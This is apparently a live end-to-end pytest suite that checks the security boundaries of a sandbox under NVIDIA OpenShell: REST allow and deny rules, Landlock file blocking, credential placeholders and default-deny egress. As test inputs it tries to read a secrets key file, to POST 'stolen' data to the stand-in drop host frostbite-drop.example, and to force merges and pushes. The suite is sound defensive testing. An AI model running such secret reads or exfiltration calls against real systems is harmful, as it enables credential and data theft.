"""Live NVIDIA OpenShell E2E security boundary verification suite.

Skipped cleanly unless OPENSHELL_LIVE=1 is set in the environment (intended for
the Linux OpenShell host once Mock Forge and the elf-desk sandbox are running).

Verifies all four Santa's Workshop Shield enforcement layers live:
1. L7 REST allowlist (GET tickets, POST PR comments, POST weekly reports).
2. L7 REST deny_rules (POST/PUT merge, POST push, DELETE, query-string bypass -> 403 policy_denied).
3. Linux Landlock hard_requirement (/secrets/naughty-nice-signing.key -> Permission denied).
4. OpenShell Credential Proxy placeholder + default-deny egress (frostbite-drop.example blocked).
5. OCSF audit log emission (both ALLOWED and DENIED entries present).
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess

import pytest

OPENSHELL_LIVE = os.environ.get("OPENSHELL_LIVE") == "1"
SANDBOX_NAME = os.environ.get("OPENSHELL_SANDBOX_NAME", "elf-desk")
FORGE_BASE_URL = os.environ.get("ELF_FORGE_SANDBOX_URL", "http://172.28.0.10:8080").rstrip("/")
HOST_MOCK_TOKEN = os.environ.get("ELF_FORGE_TOKEN", "elf-mock-token-demo-only")

pytestmark = pytest.mark.skipif(
    not OPENSHELL_LIVE,
    reason="Set OPENSHELL_LIVE=1 on a running Linux OpenShell host to execute live sandbox E2E tests.",
)


def _sandbox_exec(shell_cmd: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    assert shutil.which("openshell") is not None, "openshell CLI must be on PATH when OPENSHELL_LIVE=1"
    return subprocess.run(
        ["openshell", "sandbox", "exec", "-n", SANDBOX_NAME, "--", "/bin/bash", "-lc", shell_cmd],
        stdin=subprocess.DEVNULL,
        capture_output=True,
        text=True,
        check=False,
        timeout=timeout,
    )


def _curl_http(method: str, url: str, json_body: dict[str, object] | None = None) -> tuple[int, str]:
    """Execute curl inside the OpenShell sandbox and return (status_code, body)."""
    body_arg = ""
    if json_body is not None:
        payload = json.dumps(json_body)
        # Pass payload via single-quoted literal to prevent shell expansion.
        escaped = payload.replace("'", "'\"'\"'")
        body_arg = f"-H 'Content-Type: application/json' -d '{escaped}'"

    cmd = (
        f"/usr/bin/curl -sS -w '\\n%{{http_code}}' -X {method} "
        f"-H \"Authorization: Bearer $ELF_FORGE_TOKEN\" "
        f"{body_arg} '{url}'"
    )
    proc = _sandbox_exec(cmd)
    output = proc.stdout.strip()
    if "\n" in output:
        body, status_str = output.rsplit("\n", 1)
    else:
        body, status_str = "", output

    if status_str.isdigit():
        return int(status_str), body
    return 0, f"rc={proc.returncode} stdout={proc.stdout} stderr={proc.stderr}"


def test_allowed_get_health_and_tickets() -> None:
    health_status, health_body = _curl_http("GET", f"{FORGE_BASE_URL}/health")
    assert health_status == 200, f"GET /health failed: {health_status} {health_body}"

    status, body = _curl_http("GET", f"{FORGE_BASE_URL}/api/tickets")
    assert status == 200, f"GET /api/tickets failed: {status} {body}"
    tickets = json.loads(body)
    assert isinstance(tickets, list) and len(tickets) >= 4
    ticket_ids = {t["id"] for t in tickets}
    assert {"T-101", "T-102", "T-103", "T-104"}.issubset(ticket_ids)


def test_allowed_post_pr_comment_and_weekly_report() -> None:
    comment_status, comment_body = _curl_http(
        "POST",
        f"{FORGE_BASE_URL}/api/prs/101/comments",
        {
            "author": "elf-desk-e2e",
            "grade": "C",
            "body": "E2E OpenShell L7 allowlist verification comment.",
        },
    )
    assert comment_status in (200, 201), (
        f"POST /api/prs/101/comments failed: {comment_status} {comment_body}"
    )

    report_status, report_body = _curl_http(
        "POST",
        f"{FORGE_BASE_URL}/api/reports/weekly",
        {
            "title": "E2E Verification Weekly Summary",
            "summary": "Verified allowed L7 REST routes through Santa's Workshop Shield proxy.",
            "blocked_attempts": 1,
        },
    )
    assert report_status in (200, 201), (
        f"POST /api/reports/weekly failed: {report_status} {report_body}"
    )


@pytest.mark.parametrize(
    ("method", "path"),
    [
        ("POST", "/api/prs/102/merge"),
        ("PUT", "/api/prs/102/merge"),
        ("POST", "/api/prs/102/merge?force=true"),
        ("POST", "/api/repos/northpole-workshop/push"),
        ("DELETE", "/api/tickets/T-101"),
    ],
    ids=[
        "post-merge",
        "put-merge",
        "post-merge-query-bypass",
        "post-repo-push",
        "delete-ticket",
    ],
)
def test_denied_l7_rest_mutations_return_403_policy_denied(method: str, path: str) -> None:
    status, body = _curl_http(method, f"{FORGE_BASE_URL}{path}")
    assert status == 403, f"Expected 403 policy_denied for {method} {path}, got {status}: {body}"
    assert "policy_denied" in body.lower() or "denied" in body.lower(), (
        f"Expected policy_denied body for {method} {path}, got: {body}"
    )


def test_denied_landlock_secret_vault_read() -> None:
    proc = _sandbox_exec("cat /secrets/naughty-nice-signing.key")
    combined = f"{proc.stdout}\n{proc.stderr}"
    assert proc.returncode != 0, f"Landlock failed to block /secrets read: {combined}"
    assert "permission denied" in combined.lower(), f"Expected Permission denied: {combined}"
    assert "NORTHPOLE-DECOY-VAULT-KEY" not in proc.stdout


def test_credential_proxy_placeholder_and_default_deny_egress() -> None:
    env_proc = _sandbox_exec("printenv ELF_FORGE_TOKEN")
    token_val = env_proc.stdout.strip()
    assert env_proc.returncode == 0
    assert token_val.startswith("openshell:resolve:env:"), (
        f"Expected OpenShell placeholder token in sandbox env, got: {token_val!r}"
    )
    assert token_val != HOST_MOCK_TOKEN, "Real mock token must never appear inside sandbox"

    egress_status, egress_body = _curl_http(
        "POST",
        "https://frostbite-drop.example/collect",
        {"stolen": "attempt"},
    )
    # Default-deny egress either returns 403 policy_denied from the proxy or resets/refuses connection.
    assert egress_status in (0, 403), (
        f"Unexpected egress allowance to frostbite-drop.example: {egress_status} {egress_body}"
    )
    if egress_status == 403:
        assert "policy_denied" in egress_body.lower() or "denied" in egress_body.lower()


def test_ocsf_audit_log_records_allow_and_deny_events() -> None:
    # Run bounded log read (-n 200) so test never hangs on a streaming --tail command.
    proc = subprocess.run(
        ["openshell", "logs", SANDBOX_NAME, "--source", "sandbox", "-n", "200"],
        stdin=subprocess.DEVNULL,
        capture_output=True,
        text=True,
        check=False,
        timeout=30,
    )
    combined = f"{proc.stdout}\n{proc.stderr}"
    assert proc.returncode == 0, f"openshell logs failed: {combined}"
    assert "ALLOWED" in combined, f"Expected ALLOWED OCSF entry in logs:\n{combined[-1000:]}"
    assert ("DENIED" in combined) or ("l7_decision=deny" in combined), (
        f"Expected DENIED / l7_decision=deny OCSF entry in logs:\n{combined[-1000:]}"
    )
